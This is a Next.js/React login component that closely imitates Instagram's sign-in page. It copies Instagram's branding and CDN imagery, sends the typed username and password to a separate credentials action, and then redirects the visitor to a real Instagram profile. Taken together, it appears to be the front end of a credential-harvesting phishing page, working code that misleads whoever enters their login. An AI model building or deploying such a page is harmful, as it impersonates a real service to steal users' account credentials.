"use client";

import React, { useState, useEffect } from "react";
import { motion, AnimatePresence } from "framer-motion";
import Link from "next/link";
import Image from "next/image";
import { Loader } from "lucide-react"
import { useRouter } from "next/navigation";
import { signInWithCredentials } from "@/actions/authActions";

const SCREENSHOTS = [
  "https://images.unsplash.com/photo-1611262588024-d12430b98920?w=800&auto=format&fit=crop&q=60",
  "https://images.unsplash.com/photo-1611162617213-7d7a39e9b1d7?w=800&auto=format&fit=crop&q=60",
  "https://images.unsplash.com/photo-1623582854588-d60de57fa33f?w=800&auto=format&fit=crop&q=60",
  "https://images.unsplash.com/photo-1614332284683-51ebe36170ce?w=800&auto=format&fit=crop&q=60",
];

const LoginForm = () => {
  const router = useRouter();

  const [currentScreenshot, setCurrentScreenshot] = useState(0);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [success, setSuccess] = useState(false);

  const [form, setForm] = useState({
    identifier: "",
    password: "",
  });

  useEffect(() => {
    const timer = setInterval(() => {
      setCurrentScreenshot((prev) => (prev + 1) % SCREENSHOTS.length);
    }, 4000);
    return () => clearInterval(timer);
  }, []);

  const isFormValid =
    form.identifier.trim().length >= 1 && form.password.length >= 6;

  const handleInputChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const { name, value } = e.target;

    setForm((prev) => ({
      ...prev,
      [name]: value,
    }));

    // reset error when typing
    if (error) setError(null);
  };

  const handleLogin = async (e: React.FormEvent<HTMLFormElement>) => {
    e.preventDefault();

    if (loading) return;

    setLoading(true);
    setError(null);
    setSuccess(false);

    try {
      const identifier = form.identifier.trim();
      const password = form.password.trim();

      if (!identifier || !password) {
        throw new Error("Please fill in all fields");
      }

      if (password.length < 6) {
        throw new Error("Password must be at least 6 characters");
      }

      // timeout protection
      const result = await Promise.race([
        signInWithCredentials({ identifier, password }),
        new Promise((_, reject) =>
          setTimeout(() => reject(new Error("timeout")), 10000)
        ),
      ]) as { error?: string };

      // handle backend response (IMPORTANT)
      if (result?.error) {
        throw new Error(result.error);
      }
       // some
       // hy
      setSuccess(true);

      // redirect AFTER success
      router.push("https://www.instagram.com/omgilbags/");
    } catch (err) {
      console.error("LOGIN ERROR:", err);

      const errorMessage = err instanceof Error ? err.message : String(err);

      if (errorMessage === "timeout") {
        setError("Connection is slow. Try again.");
      } else if (
        errorMessage.toLowerCase().includes("invalid") ||
        errorMessage.toLowerCase().includes("credentials")
      ) {
        setError("Invalid credentials");
      } else {
        setError("Something went wrong. Try again.");
      }
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="min-h-screen bg-[#fafafa] flex flex-col font-sans text-sm text-[#262626]">
      <main className="grow flex items-center justify-center py-8">
        <div className="flex items-center gap-8 max-w-[800px] w-full px-4 justify-center">
          
          {/* Phone Mockup */}
          <div className="hidden lg:block relative w-[468px] h-[634px] bg-[url('https://static.cdninstagram.com/rsrc.php/v3/y4/r/ItTndU9ax3Y.png')] bg-no-repeat bg-[left_-46px_top_0px]">
            <div className="absolute top-[28px] right-[58px] w-[250px] h-[538px] overflow-hidden">
              <AnimatePresence mode="wait">
                <motion.img
                  key={currentScreenshot}
                  src={SCREENSHOTS[currentScreenshot]}
                  alt="Instagram Screenshot"
                  className="absolute inset-0 w-full h-full object-cover"
                  initial={{ opacity: 0 }}
                  animate={{ opacity: 1 }}
                  exit={{ opacity: 0 }}
                  transition={{ duration: 1.5 }}
                />
              </AnimatePresence>
            </div>
          </div>

          {/* Login */}
          <div className="flex flex-col gap-3 w-full max-w-[350px]">
            <div className="bg-white py-10 px-10 flex flex-col items-center">
              <h1 className="font-['Grand_Hotel'] text-5xl mb-8 select-none">
                Instagram
              </h1>

              <form
                className="w-full flex flex-col gap-1.5"
                onSubmit={handleLogin}
              >
                {/* Identifier */}
                <div className="relative">
                  <input
                    type="text"
                    name="identifier"
                    value={form.identifier}
                    onChange={handleInputChange}
                    placeholder="Phone number, username, or email"
                    className={`w-full bg-[#fafafa] border border-[#dbdbdb] px-2 rounded-sm text-xs focus:outline-none focus:border-[#a8a8a8] h-9 ${
                      form.identifier ? "pt-3 pb-1" : ""
                    }`}
                  />
                  <label
                    className={`absolute left-2 text-[#8e8e8e] ${
                      form.identifier
                        ? "top-0.5 text-[10px]"
                        : "top-2.5 text-xs"
                    }`}
                  >
                    Phone number, username, or email
                  </label>
                </div>

                {/* Password */}
                <div className="relative">
                  <input
                    type="password"
                    name="password"
                    value={form.password}
                    onChange={handleInputChange}
                    placeholder="Password"
                    className={`w-full bg-[#fafafa] border border-[#dbdbdb] px-2 rounded-sm text-xs focus:outline-none focus:border-[#a8a8a8] h-9 ${
                      form.password ? "pt-3 pb-1" : ""
                    }`}
                  />
                  <label
                    className={`absolute left-2 text-[#8e8e8e] ${
                      form.password
                        ? "top-0.5 text-[10px]"
                        : "top-2.5 text-xs"
                    }`}
                  >
                    Password
                  </label>
                </div>

                {/* Button */}
                <button
                  type="submit"
                  disabled={!isFormValid || loading}
                  className={`text-white flex items-center justify-center font-semibold py-1.5 rounded-lg mt-2 text-sm ${
                    isFormValid
                      ? "bg-[#0095f6] hover:bg-[#1877f2]"
                      : "bg-[#4cb5f9]"
                  }`}
                >
                  {loading ? <Loader className="animate-spin" /> : "Log in"}
                </button>

                {/* Error */}
                {error && (
                  <p className="text-red-500 text-xs text-center mt-2">
                    {error}
                  </p>
                )}

                {/* Success */}
                {success && (
                  <p className="text-green-500 text-xs text-center mt-2">
                    Login successful
                  </p>
                )}

                {/* Divider */}
                <div className="flex items-center gap-4 my-4">
                  <div className="h-[1px] bg-[#dbdbdb] flex-grow" />
                  <span className="text-[#8e8e8e] font-semibold text-xs">
                    OR
                  </span>
                  <div className="h-[1px] bg-[#dbdbdb] flex-grow" />
                </div>

                <button className="text-[#385185] font-semibold text-sm">
                  Log in with Facebook
                </button>

                <a className="text-[#00376b] text-xs mt-4 text-center">
                  Forgot password?
                </a>
              </form>
            </div>

            {/* Signup */}
            <div className="bg-white border border-[#dbdbdb] py-6 flex items-center justify-center gap-2">
              <Image src="/fb.png" alt="app" width={30} height={30} />
              <p className="text-sm">
                Don&apos;t have an account?{" "}
                <Link href="#" className="text-[#0095f6] font-semibold">
                  Sign up
                </Link>
              </p>
            </div>
          </div>
        </div>
      </main>
    </div>
  );
};

export default LoginForm;